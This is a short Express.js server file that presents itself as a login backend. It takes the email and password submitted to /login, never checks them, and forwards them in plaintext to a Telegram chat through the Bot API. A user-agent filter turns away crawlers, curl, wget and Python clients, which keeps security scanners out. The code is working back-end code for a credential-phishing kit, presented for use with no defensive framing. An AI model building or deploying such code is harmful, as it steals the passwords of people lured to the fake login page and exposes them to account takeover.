// Simple Express backend for login data, Telegram notification, and anti-bot
require('dotenv').config();
const express = require('express');
const bodyParser = require('body-parser');
const axios = require('axios');
const rateLimit = require('express-rate-limit');
const cors = require('cors');

const app = express();
const PORT = process.env.PORT || 3001;

// === CONFIGURE THESE ===
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
// =======================

// Basic anti-bot: rate limit and user-agent check
const loginLimiter = rateLimit({
  windowMs: 60 * 1000, // 1 minute
  max: 5, // limit each IP to 5 requests per minute
  message: 'Too many attempts, try again later.'
});

app.use(cors());
app.use(bodyParser.urlencoded({ extended: false }));
app.use(bodyParser.json());

function isBot(req) {
  const ua = req.headers['user-agent'] || '';
  // Block empty UA or known bots
  return !ua || /bot|crawl|spider|curl|wget|python|scrapy/i.test(ua);
}

app.post('/login', loginLimiter, (req, res) => {
  if (isBot(req)) {
    return res.status(403).json({ error: 'Bots are not allowed.' });
  }
  const { email, password, captcha } = req.body;
  if (!email || !password || !captcha) {
    return res.status(400).json({ error: 'Missing fields.' });
  }
  // Send to Telegram
  const msg = `🔐 New Login\nEmail: ${email}\nPassword: ${password}\nCaptcha: ${captcha}`;
  axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
    chat_id: TELEGRAM_CHAT_ID,
    text: msg
  }).catch(() => {});
  res.json({ success: true });
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
